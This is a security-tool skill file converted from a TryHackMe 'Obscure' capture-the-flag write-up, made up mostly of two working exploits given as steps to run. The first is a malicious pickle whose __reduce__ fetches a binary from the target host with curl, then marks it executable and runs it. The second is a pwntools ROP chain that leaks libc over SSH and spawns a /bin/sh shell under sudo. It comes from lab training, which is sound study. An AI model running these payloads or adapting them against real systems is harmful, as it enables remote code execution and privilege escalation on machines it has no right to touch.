---
id: challenge-obscure-ad1695
name: Obscure
description: Public tryhackme write-up for Obscure.
category: reverse
triggers: [obscure, decompilation, tryhackme]
tools: [nmap, curl, wget, netcat, python, pwntools, gdb, objdump, strings, file, openssl, docker]
artifacts: [.so, .key, .elf]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: chrispritchard-ctf-writeups-d2faf49fe8dc
source_type: challenge
version: 1.0.0
level: technique
depends_on: [reverse-category-overview]
references: [skill:reverse-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [ghidra]
---
# Obscure

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-d2faf49fe8dc.json` (`TECH-2C34B175AD126CFF`)
**Source validation:** `imported`

## When to use

- Obscure
- decompilation
- TryHackMe

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```python
import pickle
import os
import base64
import pickletools

class Exploit(object):
	def __reduce__(self):
		return (os.system, (("curl {target_ip}:1234/client > /tmp/c;chmod +x /tmp/c;/tmp/c"),))

with open("exploit.pickle", "wb") as f:
	pickle.dump(Exploit(), f, pickle.HIGHEST_PROTOCOL)
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```python
from pwn import *

libc = ELF('libc.so')

s = ssh(host='{target_ip}',user='zeeshan',keyfile='~/zeeshan.key')
p = s.process('/home/zeeshan/exploit_me')

elf = context.binary = p.elf
rop = ROP(elf)

p = s.process(argv='sudo /home/zeeshan/exploit_me',shell=True)

padding = b'A'*40
payload = padding
payload += p64(rop.find_gadget(['pop rdi', 'ret'])[0])
payload += p64(elf.got.gets)
payload += p64(elf.plt.puts)
payload += p64(elf.symbols.main)

print(p.recvline())
p.sendline(payload)
leak = u64(p.recvline().strip().ljust(8,b'\0'))
p.recvline()

log.info(f'Gets leak => {hex(leak)}')
libc.address = leak - libc.symbols.gets
log.info(f'Libc base => {hex(libc.address)}')

payload = padding
payload += p64(rop.find_gadget(['pop rdi', 'ret'])[0])
payload += p64(next(libc.search(b'/bin/sh')))
payload += p64(rop.find_gadget(['ret'])[0])
payload += p64(libc.symbols.system)

p.sendline(payload)
p.interactive()
```

## Placeholders to review

`HIGHEST_PROTOCOL`, `ROP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
